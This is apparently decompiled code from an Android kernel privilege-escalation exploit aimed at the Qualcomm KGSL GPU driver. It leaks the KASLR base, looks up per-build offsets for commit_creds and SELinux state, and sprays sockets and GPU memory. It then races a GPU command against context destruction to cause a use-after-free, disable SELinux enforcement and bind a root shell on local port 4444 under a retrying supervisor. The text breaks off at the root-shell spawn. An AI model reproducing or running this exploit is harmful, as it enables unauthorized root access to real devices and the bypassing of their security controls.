  local_e0.msg_control = (cpu_set_t *)0x0;
  uStack_a8 = 0;
  local_e0.msg_flags = 0;
  local_e0._52_4_ = 0;
  uStack_98 = 0;
  local_94 = 0;
  uStack_a0 = 0;
  local_e0.msg_namelen = 0;
  local_e0._12_4_ = 0;
  local_e0.msg_name = (void *)0x0;
  local_10e0.__bits[10]._4_4_ = 0;
  local_10e0.__bits[0xb]._0_4_ = 0;
  local_10e0.__bits[10]._0_4_ = 0;
  local_10e0.__bits[3] = 0;
  local_10e0.__bits[2] = 0;
  local_10e0.__bits[5] = 0;
  local_10e0.__bits[4] = 0;
  local_10e0.__bits[7] = 0;
  local_10e0.__bits[6] = 0;
  local_10e0.__bits[9]._0_4_ = 0;
  local_10e0.__bits[9]._4_4_ = 0;
  local_10e0.__bits[8] = 0;
  local_10e0.__bits[1] = 0;
  local_10e0.__bits[0] = 0;
  __system_property_get("ro.build.version.incremental",&local_10e0);
  pcVar1 = &local_10e0;
  if (local_1190 != (cpu_set_t *)0x0) {
    pcVar1 = local_1190;
  }
  if ((char)pcVar1->__bits[0] == '\0') {
    FUN_0010d61c("[-] no build id\n");
    return 1;
  }
  snprintf((char *)&local_e0,0x5c,"%s");
  iVar3 = FUN_0010d734(&local_e0);
  if (iVar3 != 0) {
    return 1;
  }
  if ((DAT_00118b90 & 1) == 0) {
    sVar11 = readlink("/proc/self/exe",(char *)&local_10e0,0xfff);
    if (sVar11 < 1) {
      piVar10 = (int *)__errno();
      pcVar12 = strerror(*piVar10);
      pcVar21 = "[-] readlink(/proc/self/exe): %s -- run with --once\n";
LAB_0010cea0:
      FUN_0010d61c(pcVar21,pcVar12);
      return 1;
    }
    *(undefined1 *)((long)local_10e0.__bits + sVar11) = 0;
    uVar17 = DAT_00118b80;
    if (DAT_00118b80 == 0) {
      _Var4 = getpid();
      _Var5 = getuid();
      FUN_0010d61c("\n=== STAGE: %s (pid=%d uid=%d) ===\n","kaslr-leak-start",_Var4,_Var5);
      uVar17 = FUN_0010d994();
      _Var4 = getpid();
      _Var5 = getuid();
      FUN_0010d61c("\n=== STAGE: %s (pid=%d uid=%d) ===\n","kaslr-leak-done",_Var4,_Var5);
      if (uVar17 == 0) goto LAB_0010ce7c;
    }
    if ((uVar17 & 0x1fffff) == 0) {
      if (uVar17 >> 0x1d == 0x7fffffc00) {
        FUN_0010d61c("[+] kbase gate ok: 0x%llx\n",uVar17);
        iVar3 = FUN_0010da88("pre-run");
        if (iVar3 == 0) {
          return 3;
        }
        uVar17 = FUN_0010dbcc(&local_10e0,&local_e0,uVar17,pcVar21);
        return uVar17;
      }
      goto LAB_0010cf14;
    }
  }
  else {
    if (DAT_00118b80 == 0) {
      _Var4 = getpid();
      _Var5 = getuid();
      FUN_0010d61c("\n=== STAGE: %s (pid=%d uid=%d) ===\n","kaslr-leak-start",_Var4,_Var5);
      DAT_00118b80 = FUN_0010d994();
      if (DAT_00118b80 == 0) {
        FUN_0010d61c("[-] need -k kbase\n");
        return 1;
      }
      _Var4 = getpid();
      _Var5 = getuid();
      FUN_0010d61c("\n=== STAGE: %s (pid=%d uid=%d) ===\n","kaslr-leak-done",_Var4,_Var5);
      if (DAT_00118b80 == 0) {
LAB_0010ce7c:
        pcVar21 = "leak returned 0";
        goto LAB_0010cf1c;
      }
    }
    if ((DAT_00118b80 & 0x1fffff) == 0) {
      if (DAT_00118b80 >> 0x1d == 0x7fffffc00) {
        FUN_0010d61c("[+] kbase=0x%llx commit_creds=0x%llx selinux=0x%llx ret=0x%llx\n",DAT_00118b80
                     ,DAT_00118b98 + DAT_00118b80,DAT_00118ba0 + DAT_00118b80,
                     DAT_00118ba8 + DAT_00118b80);
        iVar3 = open("/sys/fs/selinux/enforce",0);
        if (iVar3 < 0) {
          iVar6 = -1;
        }
        else {
          local_10e0.__bits[0] = 0;
          sVar11 = read(iVar3,&local_10e0,7);
          if (sVar11 < 1) {
            iVar6 = -1;
          }
          else {
            iVar6 = atoi((char *)&local_10e0);
          }
          close(iVar3);
        }
        DAT_00118b54 = (uint)(iVar6 != 0);
        pcVar21 = "flip selinux_state.enforcing 1->0";
        if (iVar6 == 0) {
          pcVar21 = "already permissive, stage1 only";
        }
        FUN_0010d61c("[*] enforcing=%d -> %s\n",iVar6,pcVar21);
        iVar3 = FUN_0010da88("pre-kgsl");
        if (iVar3 == 0) {
          return 3;
        }
        piVar10 = (int *)__errno();
        *piVar10 = 0;
        iVar3 = open("/dev/kgsl-3d0",2);
        DAT_00118b58 = iVar3;
        if (iVar3 < 0) {
          iVar3 = *piVar10;
          pcVar12 = strerror(iVar3);
          pcVar21 = "[-] open kgsl errno=%d (%s)\n";
        }
        else {
          local_78 = 0x16;
          *piVar10 = 0;
          iVar3 = ioctl(iVar3,0xc0080913,&local_78);
          if (iVar3 == 0) {
            DAT_00118bb0 = local_78._4_4_;
            FUN_0010d61c("[+] ctx=%u\n");
            local_1110.iov_len = 0xc000000;
            local_1110.iov_base = (undefined1 *)0x1000;
            uStack_10f8 = 0;
            local_1100 = 0;
            uStack_10e8 = 0;
            local_10f0 = 0;
            *piVar10 = 0;
            iVar3 = ioctl(DAT_00118b58,0xc0300945,&local_1110);
            if (iVar3 == 0) {
              uVar13 = FUN_0010decc(local_10f0 & 0xffffffff);
              __s = mmap((void *)0x0,0x1000,3,1,DAT_00118b58,(local_10f0 & 0xffffffff) << 0xc);
              if (__s == (void *)0xffffffffffffffff) {
                FUN_0010d61c("[-] ib mmap errno=%d\n",*piVar10);
                return 1;
              }
              memset(__s,0,0x1000);
              FUN_0010d61c("[+] ib id=%u gpu=0x%llx\n",local_10f0 & 0xffffffff,uVar13);
              uVar17 = 0;
              iVar3 = 0;
              uVar15 = 0;
              do {
                _Var18 = (&DAT_00103038)[uVar17];
                local_10e0.__bits[1] = 0x1000000;
                local_10e0.__bits[3] = 0;
                local_10e0.__bits[2] = 0;
                local_10e0.__bits[5] = 0;
                local_10e0.__bits[4] = 0;
                local_10e0.__bits[0] = _Var18;
                iVar6 = ioctl(DAT_00118b58,0xc0300945,&local_10e0);
                if (iVar6 == 0) {
                  uVar14 = uVar15 + _Var18 * 0x191;
                  iVar6 = 0;
                  do {
                    uVar16 = _Var18 + uVar15;
                    iVar20 = iVar6 + 1;
                    if (0xc0000000 < uVar16) {
                      FUN_0010d61c(0x40a8000000000000,
                                   "[!]   fill budget %.0f MB reached at sz=0x%llx n=%d -- stopping fill\n"
                                   ,_Var18,iVar20);
                      bVar2 = false;
                      iVar3 = iVar3 + iVar6 + 1;
                      goto LAB_0010d200;
                    }
                    if (iVar6 == 400) {
                      iVar20 = 0x191;
                      bVar2 = true;
                      uVar16 = uVar14;
                      iVar3 = iVar3 + 0x191;
                      goto LAB_0010d200;
                    }
                    local_10e0.__bits[1] = 0x1000000;
                    local_10e0.__bits[3] = 0;
                    local_10e0.__bits[2] = 0;
                    local_10e0.__bits[5] = 0;
                    local_10e0.__bits[4] = 0;
                    local_10e0.__bits[0] = _Var18;
                    iVar7 = ioctl(DAT_00118b58,0xc0300945,&local_10e0);
                    uVar15 = uVar15 + _Var18;
                    iVar6 = iVar20;
                  } while (iVar7 == 0);
                  bVar2 = true;
                  uVar16 = uVar15;
                  iVar3 = iVar3 + iVar20;
                }
                else {
                  iVar20 = 0;
                  bVar2 = true;
                  uVar16 = uVar15;
                }
LAB_0010d200:
                FUN_0010d61c("[*]   fill sz=0x%llx n=%d\n",_Var18,iVar20);
                if ((5 < uVar17) || (uVar17 = uVar17 + 1, uVar15 = uVar16, !bVar2)) {
                  FUN_0010d61c((double)uVar16 / 1048576.0,
                               "[+] iova filled with %d objects, %.0f MB announced\n",iVar3);
                  iVar3 = FUN_0010da88("post-fill");
                  if (iVar3 == 0) {
                    return 3;
                  }
                  FUN_0010d61c("[*] preparing sockets\n");
                  lVar19 = 0;
                  do {
                    iVar3 = socketpair(1,1,0,(int *)((long)&DAT_00118bb4 + lVar19));
                    if (iVar3 != 0) {
                      return 1;
                    }
                    FUN_0010df1c(*(undefined4 *)((long)&DAT_00118bb4 + lVar19));
                    lVar19 = lVar19 + 8;
                  } while (lVar19 != 0x80);
                  iVar3 = socketpair(1,1,0,&DAT_00118c34);
                  if (iVar3 == 0) {
                    FUN_0010df1c(DAT_00118c34);
                    pthread_create(local_10e0.__bits,(pthread_attr_t *)0x0,FUN_0010dff0,(void *)0x0)
                    ;
                    pthread_create(local_10e0.__bits + 1,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0x1);
                    pthread_create(local_10e0.__bits + 2,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0x2);
                    pthread_create(local_10e0.__bits + 3,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0x3);
                    pthread_create(local_10e0.__bits + 4,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0x4);
                    pthread_create(local_10e0.__bits + 5,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0x5);
                    pthread_create(local_10e0.__bits + 6,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0x6);
                    pthread_create(local_10e0.__bits + 7,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0x7);
                    pthread_create(local_10e0.__bits + 8,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0x8);
                    pthread_create(local_10e0.__bits + 9,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0x9);
                    pthread_create(local_10e0.__bits + 10,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0xa);
                    pthread_create(local_10e0.__bits + 0xb,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0xb);
                    pthread_create(local_10e0.__bits + 0xc,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0xc);
                    pthread_create(local_10e0.__bits + 0xd,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0xd);
                    pthread_create(local_10e0.__bits + 0xe,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0xe);
                    pthread_create(local_10e0.__bits + 0xf,(pthread_attr_t *)0x0,FUN_0010dff0,
                                   (void *)0xf);
                    pthread_create(&local_1118,(pthread_attr_t *)0x0,FUN_0010e0fc,(void *)0x0);
                    while (DAT_00118c3c < 0x10) {
                      usleep(1000);
                    }
                    FUN_0010d61c("[*] %d senders ready\n",DAT_00118c3c);
                    local_1180 = 0;
                    uStack_1168 = 0;
                    uStack_1158 = 0;
                    local_1160 = 0;
                    uStack_1150 = 0;
                    local_1140 = 0;
                    uStack_1128 = 2;
                    uStack_1130 = 0x40;
                    local_1120 = local_10f0 & 0xffffffff;
                    puStack_1178 = &local_1140;
                    local_1170 = 0x100000028;
                    local_1148 = DAT_00118bb0;
                    local_1144 = 0;
                    uStack_1138 = uVar13;
                    _Var4 = getpid();
                    _Var5 = getuid();
                    FUN_0010d61c("\n=== STAGE: %s (pid=%d uid=%d) ===\n","trigger-gpu-command",_Var4
                                 ,_Var5);
                    *piVar10 = 0;
                    iVar6 = ioctl(DAT_00118b58,0xc040094a,&local_1180);
                    iVar3 = *piVar10;
                    pcVar21 = strerror(iVar3);
                    FUN_0010d61c("[*] GPU_COMMAND r=%d errno=%d (%s) ts=%u\n",iVar6,iVar3,pcVar21,
                                 local_1144);
                    if (iVar6 != 0) {
                      _Var4 = getpid();
                      _Var5 = getuid();
                      FUN_0010d61c("\n=== STAGE: %s (pid=%d uid=%d) ===\n",
                                   "uaf-triggered-setting-flags",_Var4,_Var5);
                      DAT_00118c40 = 1;
                      DAT_00118c44 = 1;
                      uVar13 = FUN_0010e530(DAT_00118c34);
                      FUN_0010d61c("[m] sendmsg r=%zd errno=%d\n",uVar13,*piVar10);
                      _Var4 = getpid();
                      _Var5 = getuid();
                      FUN_0010d61c("\n=== STAGE: %s (pid=%d uid=%d) ===\n",
                                   "main-entering-pause-loop",_Var4,_Var5);
                      lVar19 = 0;
                      do {
                        _Var4 = getpid();
                        _Var5 = getuid();
                        FUN_0010d61c("[m-hb] alive sec=%lu pid=%d uid=%d\n",lVar19 * 0x3c,_Var4,
                                     _Var5);
                        uVar8 = 0x3c;
                        do {
                          uVar8 = sleep(uVar8);
                        } while (uVar8 != 0);
                        lVar19 = lVar19 + 1;
                      } while( true );
                    }
                    FUN_0010d61c("[-] submit succeeded -> no UAF, abort\n");
                    // WARNING: Subroutine does not return
                    _exit(2);
                  }
                  return 1;
                }
              } while( true );
            }
            iVar3 = *piVar10;
            pcVar12 = strerror(iVar3);
            pcVar21 = "[-] ib alloc errno=%d (%s)\n";
          }
          else {
            iVar3 = *piVar10;
            pcVar12 = strerror(iVar3);
            pcVar21 = "[-] CTX_CREATE errno=%d (%s)\n";
          }
        }
        FUN_0010d61c(pcVar21,iVar3,pcVar12);
        return 1;
      }
LAB_0010cf14:
      pcVar21 = "outside KASLR window";
      goto LAB_0010cf1c;
    }
  }
  pcVar21 = "not 2 MB aligned";
LAB_0010cf1c:
  FUN_0010d61c("[-] kbase gate: %s (0x%llx) -- refusing to touch kgsl\n",pcVar21);
  return 3;
}



void FUN_0010d61c(char *param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
                 undefined8 param_5,undefined8 param_6,undefined8 param_7,undefined8 param_8)

{
  uint uVar1;
  uint uVar2;
  undefined1 auStack_4f0 [8];
  undefined8 local_4e8;
  undefined8 uStack_4e0;
  undefined8 local_4d8;
  undefined8 uStack_4d0;
  undefined8 local_4c8;
  undefined8 uStack_4c0;
  undefined8 local_4b8;
  undefined1 *local_4b0;
  undefined1 **ppuStack_4a8;
  undefined1 *puStack_4a0;
  undefined8 uStack_498;
  char acStack_230 [512];
  
  puStack_4a0 = auStack_4f0;
  ppuStack_4a8 = &local_4b0;
  uStack_498 = 0xffffff80ffffffc8;
  local_4e8 = param_2;
  uStack_4e0 = param_3;
  local_4d8 = param_4;
  uStack_4d0 = param_5;
  local_4c8 = param_6;
  uStack_4c0 = param_7;
  local_4b8 = param_8;
  local_4b0 = (undefined1 *)register0x00000008;
  uVar1 = vsnprintf(acStack_230,0x200,param_1,&local_4b0);
  if (0 < (int)uVar1) {
    write(1,acStack_230,(ulong)uVar1);
    if (-1 < DAT_00118b4c) {
      write(DAT_00118b4c,acStack_230,(ulong)uVar1);
    }
    if (-1 < DAT_00118b50) {
      uVar2 = getpid();
      uVar1 = snprintf((char *)&local_4b0,600,"<6>tiramisu-q2[%d]: %.*s",(ulong)uVar2,(ulong)uVar1,
                       acStack_230);
      if (0 < (int)uVar1) {
        write(DAT_00118b50,&local_4b0,(ulong)uVar1);
      }
    }
  }
  return;
}



undefined8 FUN_0010d734(byte *param_1)

{
  byte bVar1;
  char *pcVar2;
  long lVar3;
  ulong uVar4;
  undefined8 *puVar5;
  
  uVar4 = 0xcbf29ce484222325;
  bVar1 = *param_1;
  while (bVar1 != 0) {
    param_1 = param_1 + 1;
    uVar4 = (uVar4 ^ bVar1) * 0x100000001b3;
    bVar1 = *param_1;
  }
  FUN_0010d61c("[*] build_incremental: %s\n");
  FUN_0010d61c("[*] fnv1a64(build):    0x%016llx\n",uVar4);
  FUN_0010d61c("[*] target count:      %d\n",0x9a);
  lVar3 = 0;
  puVar5 = (undefined8 *)&UNK_001030a0;
  do {
    if (puVar5[-6] == uVar4) {
      DAT_00118b98 = puVar5[-5];
      DAT_00118c48 = puVar5[-4];
      DAT_00118c50 = puVar5[-3];
      DAT_00118c58 = puVar5[-2];
      DAT_00118ba0 = puVar5[-1];
      DAT_00118c60 = *puVar5;
      DAT_00118ba8 = puVar5[1];
      DAT_00118c78 = puVar5[4];
      DAT_00118c68 = puVar5[5];
      DAT_00118c70 = puVar5[3];
      FUN_0010d61c("[*] matched table entry index %d\n");
      FUN_0010d61c("    OFF_COMMIT_CREDS  = 0x%llx\n",DAT_00118b98);
      FUN_0010d61c("    OFF_ROOT_USER     = 0x%llx\n",DAT_00118c48);
      FUN_0010d61c("    OFF_INIT_USER_NS  = 0x%llx\n",DAT_00118c50);
      FUN_0010d61c("    OFF_INIT_GROUPS   = 0x%llx\n",DAT_00118c58);
      FUN_0010d61c("    OFF_SELINUX_STATE = 0x%llx\n",DAT_00118ba0);
      FUN_0010d61c("    OFF_SECBLOB       = 0x%llx\n",DAT_00118c60);
      FUN_0010d61c("    OFF_RET           = 0x%llx\n",DAT_00118ba8);
      FUN_0010d61c("    OFF_TRACE_WCHAN   = 0x%llx\n",DAT_00118c68);
      FUN_0010d61c("    CTX_REFS_OFF      = 0x%llx\n",puVar5[2]);
      FUN_0010d61c("    CAP_FULL          = 0x%llx\n",DAT_00118c70);
      FUN_0010d61c("    TEXT_LINK         = 0x%llx\n",DAT_00118c78);
      if ((((DAT_00118b98 != 0) && (DAT_00118ba0 != 0)) && (DAT_00118ba8 != 0)) &&
         (DAT_00118c70 != 0)) {
        if (0x1fffff < DAT_00118c68) {
          FUN_0010d61c(
                      "[!] OFF_TRACE_WCHAN=0x%llx >= 0x200000 (outside scheduler range); disabling tracefs for this build\n"
                      );
          DAT_00118c68 = 0;
        }
        FUN_0010d61c("[*] effective OFF_TRACE_WCHAN=0x%llx\n",DAT_00118c68);
        return 0;
      }
      pcVar2 = "[-] table entry has zero mandatory offset\n";
      goto LAB_0010d970;
    }
    lVar3 = lVar3 + 1;
    puVar5 = puVar5 + 0x10;
  } while (lVar3 != 0x9a);
  pcVar2 = "[-] no table entry for this build\n";
LAB_0010d970:
  FUN_0010d61c(pcVar2);
  return 0xffffffff;
}



long FUN_0010d994(void)

{
  long lVar1;
  int iVar2;
  char *__s1;
  long lVar3;
  long lVar4;
  
  __s1 = getenv("Q2_KASLR_SOURCE");
  if (__s1 != (char *)0x0) {
    iVar2 = strcmp(__s1,"perf");
    if (iVar2 == 0) goto LAB_0010da10;
    iVar2 = strcmp(__s1,"tracefs");
    if (iVar2 == 0) {
      lVar3 = FUN_0010eb18();
      return lVar3;
    }
    iVar2 = strcmp(__s1,"verify");
    if (iVar2 == 0) {
      lVar3 = FUN_0010eb18();
      lVar4 = FUN_0010e658();
      if ((lVar3 != 0) && (lVar4 != 0)) {
        lVar1 = lVar3;
        if (lVar3 != lVar4) {
          lVar1 = 0;
        }
        FUN_0010d61c("[*] verify tf=%016llx perf=%016llx match=%d\n",lVar3,lVar4,lVar3 == lVar4);
        return lVar1;
      }
      FUN_0010d61c("[*] verify one side missing tf=%016llx perf=%016llx\n",lVar3,lVar4);
      if (lVar3 != 0) {
        return lVar3;
      }
      return lVar4;
    }
  }
  lVar3 = FUN_0010eb18();
  if (lVar3 != 0) {
    return lVar3;
  }
  FUN_0010d61c("[!] tracefs failed, falling back to perf\n");
LAB_0010da10:
  lVar3 = FUN_0010e658();
  return lVar3;
}



undefined8 FUN_0010da88(undefined8 param_1)

{
  int iVar1;
  int iVar2;
  ssize_t sVar3;
  char *pcVar4;
  ulong uVar5;
  undefined8 uVar6;
  ulong uVar7;
  char acStack_1040 [4096];
  
  iVar2 = open("/proc/meminfo",0);
  if (-1 < iVar2) {
    sVar3 = read(iVar2,acStack_1040,0xfff);
    close(iVar2);
    if (0 < sVar3) {
      acStack_1040[sVar3] = '\0';
      pcVar4 = strstr(acStack_1040,"MemAvailable:");
      if (pcVar4 != (char *)0x0) {
        pcVar4 = pcVar4 + 0xc;
        do {
          pcVar4 = pcVar4 + 1;
        } while (*pcVar4 == ' ');
        uVar5 = strtol(pcVar4,(char **)0x0,10);
        uVar7 = uVar5 >> 10;
        if ((long)uVar5 < 1) {
          uVar7 = 0xffffffffffffffff;
        }
        goto LAB_0010db28;
      }
    }
  }
  uVar7 = 0xffffffffffffffff;
LAB_0010db28:
  pcVar4 = getenv("Q2_MEM_FLOOR_MB");
  iVar2 = DAT_00118b48;
  if (pcVar4 != (char *)0x0) {
    iVar2 = atoi(pcVar4);
  }
  iVar1 = DAT_00118b48;
  if (0 < iVar2) {
    iVar1 = iVar2;
  }
  if ((long)uVar7 < 0) {
    FUN_0010d61c("[-] mem gate (%s): /proc/meminfo unreadable, refusing\n",param_1);
    uVar6 = 0;
  }
  else if ((long)uVar7 < (long)iVar1) {
    FUN_0010d61c("[-] mem gate (%s): MemAvailable %ld MB < floor %d MB, refusing\n",param_1,uVar7);
    uVar6 = 0;
  }
  else {
    FUN_0010d61c("[*] mem gate (%s): MemAvailable %ld MB >= floor %d MB\n",param_1,uVar7);
    uVar6 = 1;
  }
  return uVar6;
}



undefined8 FUN_0010dbcc(char *param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  bool bVar1;
  uint uVar2;
  __pid_t __pid;
  __pid_t _Var3;
  int __fd;
  ssize_t sVar4;
  char *pcVar5;
  char *pcVar6;
  char *pcVar7;
  int *piVar8;
  int iVar9;
  int iVar10;
  uint local_40cc;
  char acStack_40c8 [32];
  char acStack_40a8 [64];
  char acStack_4068 [16392];
  
  snprintf(acStack_40c8,0x20,"0x%llx",param_3);
  FUN_0010d61c("[*] supervisor: attempts=%d watchdog=%ds temp-only\n",DAT_00118b40,DAT_00118b44);
  if (0 < DAT_00118b40) {
    iVar10 = 1;
    do {
      FUN_0010d61c("[*] supervisor: attempt %d/%d\n",iVar10);
      __pid = fork();
      if (__pid < 0) {
        piVar8 = (int *)__errno();
        pcVar5 = strerror(*piVar8);
        FUN_0010d61c("[-] fork: %s\n",pcVar5);
        return 1;
      }
      if (__pid == 0) {
        execl(param_1,param_1,"--once",&DAT_001019bd,param_2,&DAT_00101f25,acStack_40c8,
              &DAT_00101f28,param_4,0);
                    // WARNING: Subroutine does not return
        _exit(0x7f);
      }
      local_40cc = 0;
      if (DAT_00118b44 < 1) {
LAB_0010ddfc:
        FUN_0010d61c("[!] supervisor: child %d did not exit within %ds and no root shell is up.\n",
                     __pid,DAT_00118b44);
        FUN_0010d61c("[!] child left running untouched. Stopping. Check /data/local/tmp/q2.log\n");
        return 4;
      }
      iVar9 = 0;
      while (_Var3 = waitpid(__pid,(int *)&local_40cc,1), _Var3 != __pid) {
        __fd = open("/proc/net/tcp",0);
        if (-1 < __fd) {
          sVar4 = read(__fd,acStack_4068,0x3fff);
          close(__fd);
          if (0 < sVar4) {
            acStack_4068[sVar4] = '\0';
            snprintf(acStack_40a8,0x40,"0100007F:%04X",0x115c);
            for (pcVar5 = strstr(acStack_4068,acStack_40a8); pcVar5 != (char *)0x0;
                pcVar5 = strstr(pcVar5 + 1,acStack_40a8)) {
              pcVar6 = strstr(pcVar5," 0A ");
              if ((pcVar6 != (char *)0x0) &&
                 ((pcVar7 = strchr(pcVar5,10), pcVar7 == (char *)0x0 || (pcVar6 < pcVar7)))) {
                FUN_0010d61c("[+] supervisor: root shell listening on 127.0.0.1:%d (child %d alive)\n"
                             ,0x115c,__pid);
                pcVar5 = "[+] ROOT ACQUIRED -- TEMP ONLY. Reboot to return to stock.\n";
                goto LAB_0010ddf0;
              }
            }
          }
        }
        usleep(250000);
        iVar9 = iVar9 + 1;
        if (DAT_00118b44 * 4 <= iVar9) goto LAB_0010ddfc;
      }
      if ((local_40cc & 0x7f) != 0) goto LAB_0010ddfc;
      uVar2 = local_40cc >> 8 & 0xff;
      if (uVar2 != 2) {
        if (uVar2 != 0) {
          FUN_0010d61c("[-] supervisor: child exited rc=%d, stopping\n");
          return 1;
        }
        pcVar5 = "[+] supervisor: child reported success\n";
LAB_0010ddf0:
        FUN_0010d61c(pcVar5);
        return 0;
      }
      FUN_0010d61c("[*] supervisor: attempt %d missed (no UAF), retrying\n",iVar10);
      bVar1 = iVar10 < DAT_00118b40;
      iVar10 = iVar10 + 1;
    } while (bVar1);
  }
  FUN_0010d61c("[-] supervisor: %d attempts exhausted, no root. Device state untouched.\n",
               DAT_00118b40);
  FUN_0010d61c("[-] The race may be patched on this build. Reboot when convenient.\n");
  return 3;
}



undefined8 FUN_0010decc(uint param_1)

{
  int iVar1;
  undefined8 local_40;
  undefined8 uStack_38;
  undefined8 local_30;
  undefined8 uStack_28;
  undefined8 uStack_20;
  ulong local_18;
  
  uStack_28 = 0;
  local_30 = 0;
  uStack_20 = 0;
  local_18 = (ulong)param_1;
  uStack_38 = 0;
  local_40 = 0;
  iVar1 = ioctl(DAT_00118b58,0xc0300947,&local_40);
  if (iVar1 != 0) {
    local_40 = 0;
  }
  return local_40;
}



void FUN_0010df1c(int param_1)

{
  long lVar1;
  uint uVar2;
  int iVar3;
  ssize_t sVar4;
  undefined4 *puVar5;
  long lVar6;
  undefined1 auStack_1034 [4096];
  undefined4 local_34;
  
  local_34 = 0x1000;
  setsockopt(param_1,1,7,&local_34,4);
  uVar2 = fcntl(param_1,3,0);
  fcntl(param_1,4,(ulong)(uVar2 | 0x800));
  memset(auStack_1034,0x41,0x1000);
  lVar1 = 0;
  do {
    lVar6 = lVar1;
    sVar4 = send(param_1,auStack_1034,0x1000,0x4000);
    lVar1 = sVar4 + lVar6;
  } while (0 < sVar4);
  iVar3 = fcntl(param_1,4,(ulong)(uVar2 & 0xfffff7ff));
  puVar5 = (undefined4 *)__errno(iVar3);
  FUN_0010d61c("   socket filled %ld bytes (errno=%d)\n",lVar6,*puVar5);
  return;
}



undefined8 FUN_0010dff0(int param_1)

{
  int iVar1;
  undefined8 uVar2;
  undefined4 *puVar3;
  cpu_set_t local_a0;
  
  local_a0.__bits[0xf] = 0;
  local_a0.__bits[0] = 1;
  local_a0.__bits[0xe] = 0;
  local_a0.__bits[0xd] = 0;
  local_a0.__bits[0xc] = 0;
  local_a0.__bits[0xb] = 0;
  local_a0.__bits[10] = 0;
  local_a0.__bits[9] = 0;
  local_a0.__bits[8] = 0;
  local_a0.__bits[7] = 0;
  local_a0.__bits[6] = 0;
  local_a0.__bits[5] = 0;
  local_a0.__bits[4] = 0;
  local_a0.__bits[3] = 0;
  local_a0.__bits[2] = 0;
  local_a0.__bits[1] = 0;
  iVar1 = sched_setaffinity(0,0x80,&local_a0);
  if (iVar1 != 0) {
    local_a0.__bits[0xf] = 0;
    local_a0.__bits[0] = 2;
    local_a0.__bits[0xe] = 0;
    local_a0.__bits[0xd] = 0;
    local_a0.__bits[0xc] = 0;
    local_a0.__bits[0xb] = 0;
    local_a0.__bits[10] = 0;
    local_a0.__bits[9] = 0;
    local_a0.__bits[8] = 0;
    local_a0.__bits[7] = 0;
    local_a0.__bits[6] = 0;
    local_a0.__bits[5] = 0;
    local_a0.__bits[4] = 0;
    local_a0.__bits[3] = 0;
    local_a0.__bits[2] = 0;
    local_a0.__bits[1] = 0;
    sched_setaffinity(0,0x80,&local_a0);
  }
  FUN_0010feb0(1,&DAT_00118c3c);
  while (DAT_00118c40 == 0) {
    usleep(0x32);
  }
  uVar2 = FUN_0010e530((&DAT_00118bb4)[(long)param_1 * 2]);
  puVar3 = (undefined4 *)__errno();
  FUN_0010d61c("[s%d] sendmsg r=%zd errno=%d\n",param_1,uVar2,*puVar3);
  return 0;
}



void FUN_0010e0fc(void)

{
  int iVar1;
  int iVar2;
  __uid_t _Var3;
  __uid_t _Var4;
  __pid_t _Var5;
  uint __seconds;
  long lVar6;
  int *piVar7;
  char *pcVar8;
  undefined4 local_c4;
  pthread_attr_t local_c0;
  undefined8 local_88;
  undefined8 uStack_80;
  undefined8 local_78;
  undefined8 uStack_70;
  undefined8 local_68;
  undefined8 uStack_60;
  undefined8 local_58;
  undefined8 uStack_50;
  undefined8 local_48;
  pthread_t pStack_28;
  
  local_48 = 0;
  local_c0.__align = 1;
  uStack_50 = 0;
  local_58 = 0;
  uStack_60 = 0;
  local_68 = 0;
  uStack_70 = 0;
  local_78 = 0;
  uStack_80 = 0;
  local_88 = 0;
  local_c0._48_8_ = 0;
  local_c0._40_8_ = 0;
  local_c0._32_8_ = 0;
  local_c0._24_8_ = 0;
  local_c0._16_8_ = 0;
  local_c0._8_8_ = 0;
  iVar1 = sched_setaffinity(0,0x80,(cpu_set_t *)&local_c0);
  if (iVar1 != 0) {
    local_48 = 0;
    local_c0.__align = 2;
    uStack_50 = 0;
    local_58 = 0;
    uStack_60 = 0;
    local_68 = 0;
    uStack_70 = 0;
    local_78 = 0;
    uStack_80 = 0;
    local_88 = 0;
    local_c0._48_8_ = 0;
    local_c0._40_8_ = 0;
    local_c0._32_8_ = 0;
    local_c0._24_8_ = 0;
    local_c0._16_8_ = 0;
    local_c0._8_8_ = 0;
    sched_setaffinity(0,0x80,(cpu_set_t *)&local_c0);
  }
  lVar6 = syscall(0xb2);
  FUN_0010d61c("[d] thread up tid=%d\n",lVar6);
  while (DAT_00118c44 == 0) {
    usleep(0x32);
  }
  usleep(5000);
  FUN_0010d61c("[d] calling DESTROY ctx=%u\n",DAT_00118bb0);
  local_c4 = DAT_00118bb0;
  piVar7 = (int *)__errno();
  *piVar7 = 0;
  iVar2 = ioctl(DAT_00118b58,0x40040914,&local_c4);
  iVar1 = *piVar7;
  pcVar8 = strerror(iVar1);
  _Var3 = getuid();
  _Var4 = geteuid();
  FUN_0010d61c("[d] DESTROY r=%d errno=%d (%s)  uid=%d euid=%d\n",iVar2,iVar1,pcVar8,_Var3,_Var4);
  _Var3 = getuid();
  if ((_Var3 == 0) && (DAT_00118b50 < 0)) {
    DAT_00118b50 = open("/dev/kmsg",1);
    if (DAT_00118b50 < 0) {
      iVar1 = *piVar7;
      pcVar8 = strerror(iVar1);
      FUN_0010d61c("[!] /dev/kmsg not writable (errno=%d %s); kmsg sink disabled\n",iVar1,pcVar8);
    }
    else {
      FUN_0010d61c("[*] /dev/kmsg opened (fd=%d)\n",DAT_00118b50);
    }
  }
  _Var5 = getpid();
  _Var3 = getuid();
  FUN_0010d61c("\n=== STAGE: %s (pid=%d uid=%d) ===\n","before-spawn-root-shell",_Var5,_Var3);
  _Var3 = getuid();
  if (_Var3 == 0) {
    pthread_attr_init(&local_c0);
